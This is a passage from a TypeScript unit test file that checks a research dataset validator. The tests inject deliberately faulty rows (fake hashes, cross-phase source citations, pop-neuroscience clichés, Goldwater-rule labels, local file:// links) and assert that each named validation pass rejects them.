      writeFileSync(srcPath, `${srcRows.map((r) => JSON.stringify(r)).join('\n')}\n`, 'utf-8')

      const rep = validateDataset(tmp)
      expect(rep.ok).toBe(false)

      // D2 assertions
      expect(
        rep.errors.some(
          (e) =>
            e.message.includes('Pass 4be latency bounds violation') &&
            e.message.includes('sub-vestibular-balance-gyroscope')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.message.includes('Pass 4be latency bounds violation') &&
            e.message.includes('sub-chemosensory-olfaction-gustation')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.message.includes('Pass 4be metabolic power violation') &&
            e.message.includes('sub-auditory-spatial-acoustic')
        )
      ).toBe(true)

      // D3 assertions
      expect(
        rep.errors.some(
          (e) =>
            e.message.includes('Pass 4bj P8.06 quarantined source violation') &&
            e.message.includes('fcst-pre-bci-fda-clinical-pma-2030')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.message.includes('Pass 4bj P8.06 preregistered issuer violation') &&
            e.message.includes('fcst-pre-bci-fda-elective-healthy-2035')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.message.includes('Pass 4bj P8.06 external linkage violation') &&
            e.message.includes('fcst-mc-23937-brain-to-brain-2049')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.message.includes('Pass 4bj P8.06 external linkage violation') &&
            e.message.includes('fcst-mc-372-wbe-before-hlai-2040')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.message.includes('Pass 4bj P8.06 external probability band violation') &&
            e.message.includes('forbids partial one-sided band') &&
            e.message.includes('fcst-mc-2955-musk-implant-by-2035')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.message.includes('Pass 4bj P8.06 external probability band violation') &&
            e.message.includes('null band allowed only for forecaster_type="metaculus_community"') &&
            e.message.includes('fcst-lab-neuralink-elective-bci-2035')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.message.includes('Pass 4bj P8.06 external probability band violation') &&
            e.message.includes('requires strict low < prob < high') &&
            e.message.includes('fcst-mc-4319-us-college-attendance-2040')
        )
      ).toBe(true)

      // D4 assertions
      for (const hubUrl of hubUrls) {
        expect(
          rep.errors.some((e) =>
            e.message.includes(`Pass 4bk Phase 8 provenance violation: bare-root canonical_url "${hubUrl}"`)
          )
        ).toBe(true)
      }
    } finally {
      rmSync(tmp, { recursive: true, force: true })
    }
  }, 30_000)

  test('Pass 4bl (P9.01): hard-fails on missing class / <10 rows, weak myth refutation, affirmative pop-neuro cliché & Goldwater label, unreferenced src-p901-* & synthetic SHA, and non-p901 Finding #95 bleed', () => {
    const tmp = mkdtempSync(join(tmpdir(), 'ai-research-p901-p4bl-'))
    try {
      copyRepoToTmp(tmp)

      // 1-3: Mutate neuromodulatory-loops.yaml (drop opioid row -> 9 rows & missing class; weak myth; cliché; Goldwater label)
      const loopsPath = join(tmp, 'data', 'evolutionary-dynamics', 'neuromodulatory-loops.yaml')
      const loops = (Bun.YAML.parse(readFileSync(loopsPath, 'utf-8')) as Record<string, unknown>[]).filter(
        (r) => r.id !== 'loop-opioid-hedonic-consummation-buffering'
      )
      const l0 = loops[0]
      const l1 = loops[1]
      const l2 = loops[2]
      if (l0 && l1 && l2) {
        l0.popular_myth_corrected =
          'Dopamine signaling tracks reward prediction errors and motivational vigor across mammalian and vertebrate foraging contexts.'
        l1.core_computational_role =
          'This circuit acts purely as a cuddle hormone driving automatic universal social warmth across all groups.'
        l2.economic_and_tech_incentive_mapping =
          'Founders act like a textbook narcissist across hyperscaler capital-allocation boardrooms and compute cycles.'
      }
      writeFileSync(loopsPath, `${Bun.YAML.stringify(loops, null, 2)}\n`, 'utf-8')

      // 4: Append unreferenced src-p901-* source + synthetic JSON-metadata SHA-256
      const srcPath = join(tmp, 'data', 'observations', 'sources.jsonl')
      const synRowBase = {
        canonical_url: 'https://api.openalex.org/works/W9999999901',
        source_kind: 'paper',
        title: 'Unreferenced P9.01 Synthetic SHA Test Paper',
        authors_or_org: 'Test Author',
        published_at: '2024-01-01'
      }
      const synSha = createHash('sha256').update(JSON.stringify(synRowBase)).digest('hex')
      const badSrc = {
        source_id: 'src-p901-orphan-syn-test',
        ...synRowBase,
        captured_at: '2026-12-30T00:00:00Z',
        wayback_url: null,
        license_spdx: 'CC0-1.0',
        storage_mode: 'metadata_only',
        content_sha256: synSha,
        local_path: null,
        citation_count: null,
        citation_velocity_per_yr: null
      }
      writeFileSync(srcPath, `${readFileSync(srcPath, 'utf-8').trimEnd()}\n${JSON.stringify(badSrc)}\n`, 'utf-8')

      // 4b: Append non-permissive full_markdown_snapshot src-p901-* row (rejected by Pass 1 schema allowlist)
      const badSnapSrc = {
        source_id: 'src-p901-bad-snap-test',
        source_kind: 'paper',
        title: 'Non-Permissive Snapshot P9.01 Test Paper',
        authors_or_org: 'Test Author',
        published_at: '2024-01-01',
        captured_at: '2026-12-30T00:00:00Z',
        canonical_url: 'https://api.openalex.org/works/W9999999911',
        wayback_url: null,
        license_spdx: 'All-Rights-Reserved',
        storage_mode: 'full_markdown_snapshot',
        content_sha256: '0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef',
        local_path: 'content/sources/open-cards/fake-p901.md',
        citation_count: null,
        citation_velocity_per_yr: null
      }
      writeFileSync(srcPath, `${readFileSync(srcPath, 'utf-8').trimEnd()}\n${JSON.stringify(badSnapSrc)}\n`, 'utf-8')

      // 5: Append P9.01 finding citing non-src-p901-* source
      const findPath = join(tmp, 'data', 'synthesis', 'findings.jsonl')
      const badFinding = {
        finding_id: 'find-p901-bleed-test',
        recorded_at: '2026-12-30',
        step_id: 'P9.01',
        finding_kind: 'empirical_law',
        title: 'Test P9.01 Finding With Cross-Phase Source Bleed',
        rings: ['3D', '2'],
        paper_ids: ['paper_9', 'paper_3'],
        evidence_tier: 'E4_EMPIRICAL_FORENSIC',
        confidence_level: 'high',
        headline_claim: 'Negative unit test verifying Pass 4bl rejects non-src-p901-* source citations.',
        quantitative_effect_summary: '10 neuromodulatory loops tested across 5 negative fault injections.',
        baseline_or_prior_refuted: 'Permits cross-phase source bleed inside Ring 3D P9.01 findings.',
        counter_evidence_and_limits: 'Synthetic negative test fixture only.',
        falsification_trigger: 'Never merged; verifies validator hard-fail rejection.',
        linked_mechanism_ids: ['mech-performative-niche-construction-power-ess'],
        linked_blocker_ids: ['blk/capex-depreciation-patience'],
        linked_regime_ids: ['regime-b-jagged-tool-ai'],
        source_ids: ['src-p901-schultz-1997', 'src-p801-zador-2019']
      }
      writeFileSync(findPath, `${readFileSync(findPath, 'utf-8').trimEnd()}\n${JSON.stringify(badFinding)}\n`, 'utf-8')

      const rep = validateDataset(tmp)
      expect(rep.ok).toBe(false)
      expect(rep.errors.some((e) => e.message.includes('Pass 4bl Ring 3D taxonomy violation'))).toBe(true)
      expect(
        rep.errors.some((e) =>
          e.message.includes(
            'Pass 4bl Ring 3D class coverage violation: missing primary_neuromodulator_class "endogenous_opioid_hedonic"'
          )
        )
      ).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4bl myth-refutation violation'))).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4bl anti-pop-science violation'))).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4bl Goldwater-Rule violation'))).toBe(true)
      expect(
        rep.errors.some((e) =>
          e.message.includes('Pass 4bl zero-unreferenced src-p901-* linkage violation: "src-p901-orphan-syn-test"')
        )
      ).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4bl P9.01 zero-synthetic-JSON-SHA guard violation'))).toBe(
        true
      )
      expect(
        rep.errors.some((e) =>
          e.message.includes(
            'Pass 4bl P9.01 storage_mode violation: "src-p901-orphan-syn-test" has disallowed storage_mode="metadata_only"'
          )
        )
      ).toBe(true)
      expect(
        rep.errors.some((e) => e.message.includes('Pass 4bl P9.01 local_path violation: "src-p901-orphan-syn-test"'))
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.pass === 'schema' &&
            e.table === 'sources' &&
            e.message.includes(
              'storage_mode "full_markdown_snapshot" requires a permissive SPDX license; got "All-Rights-Reserved"'
            )
        )
      ).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4bl P9.01 source-isolation violation'))).toBe(true)
    } finally {
      rmSync(tmp, { recursive: true, force: true })
    }
  }, 30_000)

  test('Pass 4bm (P9.02): hard-fails on unreferenced src-p902-*, synthetic SHA, cross-phase bleed, weak baseline/counter-evidence, pop-neuro cliché & Goldwater label, and monograph file:// URI / missing anchor', () => {
    const tmp = mkdtempSync(join(tmpdir(), 'ai-research-p902-p4bm-'))
    try {
      copyRepoToTmp(tmp)

      // (a) + (e) Unreferenced src-p902-* source with synthetic JSON-metadata SHA-256
      const srcPath = join(tmp, 'data', 'observations', 'sources.jsonl')
      const synRowBase = {
        canonical_url: 'https://api.openalex.org/works/W9999999902',
        source_kind: 'paper',
        title: 'Unreferenced P9.02 Synthetic SHA Test Paper',
        authors_or_org: 'Test Author',
        published_at: '2024-01-01'
      }
      const synSha = createHash('sha256').update(JSON.stringify(synRowBase)).digest('hex')
      const badSrc = {
        source_id: 'src-p902-orphan-syn-test',
        ...synRowBase,
        captured_at: '2026-12-30T00:00:00Z',
        wayback_url: null,
        license_spdx: 'CC0-1.0',
        storage_mode: 'metadata_only',
        content_sha256: synSha,
        local_path: null,
        citation_count: null,
        citation_velocity_per_yr: null
      }
      writeFileSync(srcPath, `${readFileSync(srcPath, 'utf-8').trimEnd()}\n${JSON.stringify(badSrc)}\n`, 'utf-8')

      // (b) + (c) + (d) Bad P9.02 finding: cross-phase bleed, null baseline, short counter, pop-neuro cliché & Goldwater label
      const findPath = join(tmp, 'data', 'synthesis', 'findings.jsonl')
      const badFinding = {
        finding_id: 'find-p902-negative-test',
        recorded_at: '2026-12-30',
        step_id: 'P9.02',
        finding_kind: 'cross_ring_paradox',
        title: 'Negative Test Invoking Triune Brain Myth',
        rings: ['3D', '2'],
        paper_ids: ['paper_9', 'paper_3'],
        evidence_tier: 'E4_EMPIRICAL_FORENSIC',
        confidence_level: 'high',
        headline_claim: 'Founders behave like a textbook narcissist inside negative test fixtures.',
        quantitative_effect_summary: '48 sources tested across 6 fault injections.',
        baseline_or_prior_refuted: null,
        counter_evidence_and_limits: 'Too short for 120-char minimum.',
        falsification_trigger:
          'Never merged into canonical; confirms Pass 4bm rejects incomplete falsification and source bleed.',
        linked_mechanism_ids: ['mech-performative-niche-construction-power-ess'],
        linked_blocker_ids: ['blk/capex-depreciation-patience'],
        linked_regime_ids: ['regime-b-jagged-tool-ai'],
        source_ids: ['src-p902-perdomo-2020', 'src-p901-schultz-1997']
      }
      writeFileSync(findPath, `${readFileSync(findPath, 'utf-8').trimEnd()}\n${JSON.stringify(badFinding)}\n`, 'utf-8')

      // (f) Inject local file:// URI and drop required structural anchor "Falsification"
      const dossierPath = join(tmp, 'content', 'evolutionary-dynamics', 'performative-niche-construction-framework.md')
      const stripped = `${readFileSync(dossierPath, 'utf-8').replaceAll(/falsification/gi, 'disproof')}\nSee file:///Users/example/local.md\n`
      writeFileSync(dossierPath, stripped, 'utf-8')

      const rep = validateDataset(tmp)
      expect(rep.ok).toBe(false)
      expect(
        rep.errors.some((e) =>
          e.message.includes('Pass 4bm zero-unreferenced src-p902-* linkage violation: "src-p902-orphan-syn-test"')
        )
      ).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4bm P9.02 zero-synthetic-JSON-SHA guard violation'))).toBe(
        true
      )
      expect(rep.errors.some((e) => e.message.includes('Pass 4bm P9.02 source-isolation violation'))).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4bm P9.02 baseline_or_prior_refuted violation'))).toBe(
        true
      )
      expect(rep.errors.some((e) => e.message.includes('Pass 4bm P9.02 counter-evidence length violation'))).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4bm anti-pop-science violation'))).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4bm Goldwater-Rule violation'))).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4bm P9.02 monograph portability violation'))).toBe(true)
      expect(
        rep.errors.some((e) =>
          e.message.includes(
            'Pass 4bm P9.02 monograph anchor violation: missing required section anchor "Falsification"'
          )
        )
      ).toBe(true)
    } finally {
      rmSync(tmp, { recursive: true, force: true })
    }
  }, 30_000)

  test('Pass 4bm (P9.02): hard-fails when monograph is missing', () => {
    const tmp = mkdtempSync(join(tmpdir(), 'ai-research-p902-p4bm-missing-'))
    try {
      copyRepoToTmp(tmp)
      rmSync(join(tmp, 'content', 'evolutionary-dynamics', 'performative-niche-construction-framework.md'), {
        force: true
      })
      const rep = validateDataset(tmp)
      expect(rep.ok).toBe(false)
      expect(rep.errors.some((e) => e.message.includes('Pass 4bm P9.02 monograph lock violation'))).toBe(true)
    } finally {
      rmSync(tmp, { recursive: true, force: true })
    }
  }, 30_000)

  test('Pass 4bn (P9.03): hard-fails on polarity imbalance/missing cell, short counter/falsification, pop-neuro & Goldwater labels, unreferenced src-p903-* & synthetic SHA, Finding #97 bleed, and dossier file:// / missing anchor', () => {
    const tmp = mkdtempSync(join(tmpdir(), 'ai-research-p903-p4bn-'))
    try {
      copyRepoToTmp(tmp)

      // (a), (b), (c): Mutate niche-construction-equilibria.jsonl
      const casesPath = join(tmp, 'data', 'evolutionary-dynamics', 'niche-construction-equilibria.jsonl')
      const rows = readFileSync(casesPath, 'utf-8')
        .split('\n')
        .filter((l) => l.trim().length > 0)
        .map((l) => JSON.parse(l) as Record<string, unknown>)
        .filter((r) => r.case_id !== 'case-primate-dominance-rhp-ess')
      const c0 = rows[0]
      const c1 = rows[1]
      if (c0 && c1) {
        c0.steelmanned_counter_explanation = 'Too short counter explanation for the 100-char minimum.'
        c0.falsification_condition = 'Too short falsification for the 80-char minimum.'
        c1.dominant_strategy_description =
          'Executives act as a textbook narcissist following a lizard brain impulse with investment advice implications.'
      }
      writeFileSync(casesPath, `${rows.map((r) => JSON.stringify(r)).join('\n')}\n`, 'utf-8')

      // (d): Append unreferenced src-p903-* source with synthetic JSON-metadata SHA-256
      const srcPath = join(tmp, 'data', 'observations', 'sources.jsonl')
      const synRowBase = {
        canonical_url: 'https://api.openalex.org/works/W9999999903',
        source_kind: 'paper',
        title: 'Unreferenced P9.03 Synthetic SHA Test Paper',
        authors_or_org: 'Test Author',
        published_at: '2024-01-01'
      }
      const synSha = createHash('sha256').update(JSON.stringify(synRowBase)).digest('hex')
      const badSrc = {
        source_id: 'src-p903-orphan-syn-test',
        ...synRowBase,
        captured_at: '2026-12-30T00:00:00Z',
        wayback_url: null,
        license_spdx: 'CC0-1.0',
        storage_mode: 'metadata_only',
        content_sha256: synSha,
        local_path: null,
        citation_count: null,
        citation_velocity_per_yr: null
      }
      writeFileSync(srcPath, `${readFileSync(srcPath, 'utf-8').trimEnd()}\n${JSON.stringify(badSrc)}\n`, 'utf-8')

      // (e): Append P9.03 finding with cross-phase bleed
      const findPath = join(tmp, 'data', 'synthesis', 'findings.jsonl')
      const badFinding = {
        finding_id: 'find-p903-bleed-test',
        recorded_at: '2026-12-30',
        step_id: 'P9.03',
        finding_kind: 'cross_ring_paradox',
        title: 'Negative Test P9.03 Bleed',
        rings: ['3D', '2'],
        paper_ids: ['paper_9', 'paper_3'],
        evidence_tier: 'E4_EMPIRICAL_FORENSIC',
        confidence_level: 'high',
        headline_claim: 'Negative test verifying Pass 4bn blocks non-src-p903-* bleed.',
        quantitative_effect_summary: 'Tests cross-phase isolation on Finding #97.',
        baseline_or_prior_refuted: 'Allows cross-phase source bleed into P9.03.',
        counter_evidence_and_limits:
          'Synthetic negative test fixture strictly verifying that Pass 4bn rejects cross-phase source IDs and keeps every Ring 3D source ledger isolated.',
        falsification_trigger:
          'Never merged into canonical; confirms validator hard-fail rejection on P9.03 finding isolation.',
        linked_mechanism_ids: ['mech-performative-niche-construction-power-ess'],
        linked_blocker_ids: ['blk/capex-depreciation-patience'],
        linked_regime_ids: ['regime-b-jagged-tool-ai'],
        source_ids: ['src-p903-ostrom-1990-governing', 'src-p902-perdomo-2020']
      }
      writeFileSync(findPath, `${readFileSync(findPath, 'utf-8').trimEnd()}\n${JSON.stringify(badFinding)}\n`, 'utf-8')

      // (f): Inject file:// URI and remove required anchor "Ostrom"
      const dossierPath = join(tmp, 'content', 'evolutionary-dynamics', 'power-ess-vs-cooperative-equilibria.md')
      const stripped = `${readFileSync(dossierPath, 'utf-8').replaceAll(/ostrom/gi, 'scholar')}\nSee file:///Users/example/local.md\n`
      writeFileSync(dossierPath, stripped, 'utf-8')

      const rep = validateDataset(tmp)
      expect(rep.ok).toBe(false)
      expect(rep.errors.some((e) => e.message.includes('Pass 4bn P9.03 polarity balance violation'))).toBe(true)
      expect(
        rep.errors.some((e) =>
          e.message.includes(
            'Pass 4bn P9.03 full-factorial cell violation: missing (biological_primate, power_ess_lock_in)'
          )
        )
      ).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4bn P9.03 counter-explanation depth violation'))).toBe(
        true
      )
      expect(rep.errors.some((e) => e.message.includes('Pass 4bn P9.03 falsification depth violation'))).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4bn anti-pop-science violation'))).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4bn Goldwater-Rule violation'))).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4bn non-investment-advice violation'))).toBe(true)
      expect(
        rep.errors.some((e) =>
          e.message.includes('Pass 4bn zero-unreferenced src-p903-* linkage violation: "src-p903-orphan-syn-test"')
        )
      ).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4bn P9.03 zero-synthetic-JSON-SHA guard violation'))).toBe(
        true
      )
      expect(rep.errors.some((e) => e.message.includes('Pass 4bn P9.03 source-isolation violation'))).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4bn P9.03 dossier portability violation'))).toBe(true)
      expect(
        rep.errors.some((e) =>
          e.message.includes('Pass 4bn P9.03 dossier anchor violation: missing required section anchor "Ostrom"')
        )
      ).toBe(true)
    } finally {
      rmSync(tmp, { recursive: true, force: true })
    }
  }, 30_000)

  test('Pass 4bn (P9.03): hard-fails when dossier is missing', () => {
    const tmp = mkdtempSync(join(tmpdir(), 'ai-research-p903-p4bn-missing-'))
    try {
      copyRepoToTmp(tmp)
      rmSync(join(tmp, 'content', 'evolutionary-dynamics', 'power-ess-vs-cooperative-equilibria.md'), {
        force: true
      })
      const rep = validateDataset(tmp)
      expect(rep.ok).toBe(false)
      expect(rep.errors.some((e) => e.message.includes('Pass 4bn P9.03 dossier lock violation'))).toBe(true)
    } finally {
      rmSync(tmp, { recursive: true, force: true })
    }
  }, 30_000)

  test('Pass 4bo (P9.04): hard-fails on unreferenced src-p904-* & synthetic SHA, Finding #98 bleed, weak depths, missing mechanism link, pop-neuro/Goldwater/advice bans, net off-BS drift, and dossier file:// / missing anchor', () => {
    const tmp = mkdtempSync(join(tmpdir(), 'ai-research-p904-p4bo-'))
    try {
      copyRepoToTmp(tmp)

      // (a) + (b): Append unreferenced src-p904-* source with synthetic JSON-metadata SHA-256
      const srcPath = join(tmp, 'data', 'observations', 'sources.jsonl')
      const synRowBase = {
        canonical_url: 'https://api.openalex.org/works/W9999999904',
        source_kind: 'paper',
        title: 'Unreferenced P9.04 Synthetic SHA Test Paper',
        authors_or_org: 'Test Author',
        published_at: '2024-01-01'
      }
      const synSha = createHash('sha256').update(JSON.stringify(synRowBase)).digest('hex')
      const badSrc = {
        source_id: 'src-p904-orphan-syn-test',
        ...synRowBase,
        captured_at: '2026-12-30T00:00:00Z',
        wayback_url: null,
        license_spdx: 'CC0-1.0',
        storage_mode: 'metadata_only',
        content_sha256: synSha,
        local_path: null,
        citation_count: null,
        citation_velocity_per_yr: null
      }
      writeFileSync(srcPath, `${readFileSync(srcPath, 'utf-8').trimEnd()}\n${JSON.stringify(badSrc)}\n`, 'utf-8')

      // (c) + (d) + (e): Mutate canonical P9.04 finding to drop one required mechanism link, shorten depths, add bleed & hygiene violations
      const findPath = join(tmp, 'data', 'synthesis', 'findings.jsonl')
      const findingRows = readFileSync(findPath, 'utf-8')
        .split('\n')
        .filter((l) => l.trim().length > 0)
        .map((l) => JSON.parse(l) as Record<string, unknown>)
      const p904Row = findingRows.find((r) => r.step_id === 'P9.04')
      expect(p904Row).toBeDefined()
      if (p904Row) {
        p904Row.source_ids = [
          ...(Array.isArray(p904Row.source_ids) ? (p904Row.source_ids as string[]) : []),
          'src-p903-ostrom-1990-governing'
        ]
        p904Row.linked_mechanism_ids = [
          'mech-performative-niche-construction-power-ess',
          'mech-founder-concentration-governance-drift'
        ]
        p904Row.baseline_or_prior_refuted = 'Too short'
        p904Row.counter_evidence_and_limits = 'Too short for 120 chars.'
        p904Row.headline_claim =
          'Executives exhibit lizard brain psychopath behavior with investment advice implications in negative fixture.'
      }
      writeFileSync(findPath, `${findingRows.map((r) => JSON.stringify(r)).join('\n')}\n`, 'utf-8')

      // Guard 6 check: flip one net off-BS deal off so count becomes 7 instead of 8
      const sfaPath = join(tmp, 'data', 'macro', 'structured-financing-deals.jsonl')
      const sfaRows = readFileSync(sfaPath, 'utf-8')
        .split('\n')
        .filter((l) => l.trim().length > 0)
        .map((l) => JSON.parse(l) as Record<string, unknown>)
      const firstOffBs = sfaRows.find((r) => r.include_in_net_off_bs_sum === true)
      if (firstOffBs) firstOffBs.include_in_net_off_bs_sum = false
      writeFileSync(sfaPath, `${sfaRows.map((r) => JSON.stringify(r)).join('\n')}\n`, 'utf-8')

      // (f): Inject file:// URI and remove required anchor "Antitrust"
      const dossierPath = join(
        tmp,
        'content',
        'evolutionary-dynamics',
        'structural-non-moralism-frontier-ai-capital.md'
      )
      const stripped = `${readFileSync(dossierPath, 'utf-8').replaceAll(/antitrust/gi, 'competition')}\nSee file:///Users/example/local.md\n`
      writeFileSync(dossierPath, stripped, 'utf-8')

      const rep = validateDataset(tmp)
      expect(rep.ok).toBe(false)
      expect(
        rep.errors.some((e) =>
          e.message.includes('Pass 4bo zero-unreferenced src-p904-* linkage violation: "src-p904-orphan-syn-test"')
        )
      ).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4bo P9.04 zero-synthetic-JSON-SHA guard violation'))).toBe(
        true
      )
      expect(rep.errors.some((e) => e.message.includes('Pass 4bo P9.04 source-isolation violation'))).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4bo P9.04 baseline_or_prior_refuted violation'))).toBe(
        true
      )
      expect(rep.errors.some((e) => e.message.includes('Pass 4bo P9.04 counter-evidence length violation'))).toBe(true)
      expect(
        rep.errors.some((e) =>
          e.message.includes(
            'Pass 4bo P9.04 mechanism-link violation: P9.04 findings must link "mech-deflation-capex-margin-squeeze"'
          )
        )
      ).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4bo anti-pop-science violation'))).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4bo Goldwater-Rule violation'))).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4bo non-investment-advice violation'))).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4bo P9.04 anti-double-count violation'))).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4bo P9.04 dossier portability violation'))).toBe(true)
      expect(
        rep.errors.some((e) =>
          e.message.includes('Pass 4bo P9.04 dossier anchor violation: missing required section anchor "Antitrust"')
        )
      ).toBe(true)
    } finally {
      rmSync(tmp, { recursive: true, force: true })
    }
  }, 30_000)

  test('Pass 4bo (P9.04): hard-fails when dossier is missing', () => {
    const tmp = mkdtempSync(join(tmpdir(), 'ai-research-p904-p4bo-missing-'))
    try {
      copyRepoToTmp(tmp)
      rmSync(join(tmp, 'content', 'evolutionary-dynamics', 'structural-non-moralism-frontier-ai-capital.md'), {
        force: true
      })
      const rep = validateDataset(tmp)
      expect(rep.ok).toBe(false)
      expect(rep.errors.some((e) => e.message.includes('Pass 4bo P9.04 dossier lock violation'))).toBe(true)
    } finally {
      rmSync(tmp, { recursive: true, force: true })
    }
  }, 30_000)

  test('Pass 4bp (P9.05): hard-fails on unreferenced src-p905-* & synthetic SHA, Finding #99 bleed, missing paper_12, weak depths, missing mechanism link, pop-neuro/Goldwater/advice bans, net off-BS drift, and monograph file:// / missing anchor', () => {
    const tmp = mkdtempSync(join(tmpdir(), 'ai-research-p905-p4bp-'))
    try {
      copyRepoToTmp(tmp)

      // (a) + (b): Append unreferenced src-p905-* source with synthetic JSON-metadata SHA-256
      const srcPath = join(tmp, 'data', 'observations', 'sources.jsonl')
      const synRowBase = {
        canonical_url: 'https://api.openalex.org/works/W9999999905',
        source_kind: 'paper',
        title: 'Unreferenced P9.05 Synthetic SHA Test Paper',
        authors_or_org: 'Test Author',
        published_at: '2024-01-01'
      }
      const synSha = createHash('sha256').update(JSON.stringify(synRowBase)).digest('hex')
      const badSrc = {
        source_id: 'src-p905-orphan-syn-test',
        ...synRowBase,
        captured_at: '2026-12-30T00:00:00Z',
        wayback_url: null,
        license_spdx: 'CC0-1.0',
        storage_mode: 'metadata_only',
        content_sha256: synSha,
        local_path: null,
        citation_count: null,
        citation_velocity_per_yr: null
      }
      writeFileSync(srcPath, `${readFileSync(srcPath, 'utf-8').trimEnd()}\n${JSON.stringify(badSrc)}\n`, 'utf-8')

      // (c) + (d) + (e): Mutate canonical P9.05 finding for bleed, missing paper_12, missing mechanism, weak depths & banned prose
      const findPath = join(tmp, 'data', 'synthesis', 'findings.jsonl')
      const findingRows = readFileSync(findPath, 'utf-8')
        .split('\n')
        .filter((l) => l.trim().length > 0)
        .map((l) => JSON.parse(l) as Record<string, unknown>)
      const p905Row = findingRows.find((r) => r.step_id === 'P9.05')
      expect(p905Row).toBeDefined()
      if (p905Row) {
        p905Row.source_ids = [
          ...(Array.isArray(p905Row.source_ids) ? (p905Row.source_ids as string[]) : []),
          'src-p904-coase-1937-firm'
        ]
        p905Row.paper_ids = ['paper_9']
        p905Row.linked_mechanism_ids = ['mech-performative-niche-construction-power-ess']
        p905Row.baseline_or_prior_refuted = 'Too short'
        p905Row.counter_evidence_and_limits = 'Too short for 120 chars.'
        p905Row.headline_claim =
          'Executives chase alpha male dopamine hit and psychopath investment advice inside negative fixture.'
      }
      writeFileSync(findPath, `${findingRows.map((r) => JSON.stringify(r)).join('\n')}\n`, 'utf-8')

      // (f): Flip one net off-BS deal off so count becomes 7 instead of 8
      const sfaPath = join(tmp, 'data', 'macro', 'structured-financing-deals.jsonl')
      const sfaRows = readFileSync(sfaPath, 'utf-8')
        .split('\n')
        .filter((l) => l.trim().length > 0)
        .map((l) => JSON.parse(l) as Record<string, unknown>)
      const firstOffBs = sfaRows.find((r) => r.include_in_net_off_bs_sum === true)
      if (firstOffBs) firstOffBs.include_in_net_off_bs_sum = false
      writeFileSync(sfaPath, `${sfaRows.map((r) => JSON.stringify(r)).join('\n')}\n`, 'utf-8')

      // (g): Inject local file:// URI and drop required anchor "Granovetter"
      const monographPath = join(tmp, 'content', 'evolutionary-dynamics', 'replicator-dynamics-and-niche-lock-in.md')
      const stripped = `${readFileSync(monographPath, 'utf-8').replaceAll(/granovetter/gi, 'theorist')}\nSee file:///Users/example/local.md\n`
      writeFileSync(monographPath, stripped, 'utf-8')

      const rep = validateDataset(tmp)
      expect(rep.ok).toBe(false)
      expect(
        rep.errors.some((e) =>
          e.message.includes('Pass 4bp zero-unreferenced src-p905-* linkage violation: "src-p905-orphan-syn-test"')
        )
      ).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4bp P9.05 zero-synthetic-JSON-SHA guard violation'))).toBe(
        true
      )
      expect(rep.errors.some((e) => e.message.includes('Pass 4bp P9.05 source-isolation violation'))).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4bp P9.05 Paper XII linkage violation'))).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4bp P9.05 baseline_or_prior_refuted violation'))).toBe(
        true
      )
      expect(rep.errors.some((e) => e.message.includes('Pass 4bp P9.05 counter-evidence length violation'))).toBe(true)
      expect(
        rep.errors.some((e) =>
          e.message.includes(
            'Pass 4bp P9.05 mechanism-link violation: P9.05 findings must link "mech-deflation-capex-margin-squeeze"'
          )
        )
      ).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4bp anti-pop-science violation'))).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4bp Goldwater-Rule violation'))).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4bp non-investment-advice violation'))).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4bp P9.05 anti-double-count violation'))).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4bp P9.05 monograph portability violation'))).toBe(true)
      expect(
        rep.errors.some((e) =>
          e.message.includes('Pass 4bp P9.05 monograph anchor violation: missing required section anchor "Granovetter"')
        )
      ).toBe(true)
    } finally {
      rmSync(tmp, { recursive: true, force: true })
    }
  }, 30_000)

  test('Pass 4bp (P9.05): hard-fails when monograph is missing', () => {
    const tmp = mkdtempSync(join(tmpdir(), 'ai-research-p905-p4bp-missing-'))
    try {
      copyRepoToTmp(tmp)
      rmSync(join(tmp, 'content', 'evolutionary-dynamics', 'replicator-dynamics-and-niche-lock-in.md'), {
        force: true
      })
      const rep = validateDataset(tmp)
      expect(rep.ok).toBe(false)
      expect(rep.errors.some((e) => e.message.includes('Pass 4bp P9.05 monograph lock violation'))).toBe(true)
    } finally {
      rmSync(tmp, { recursive: true, force: true })
    }
  }, 30_000)

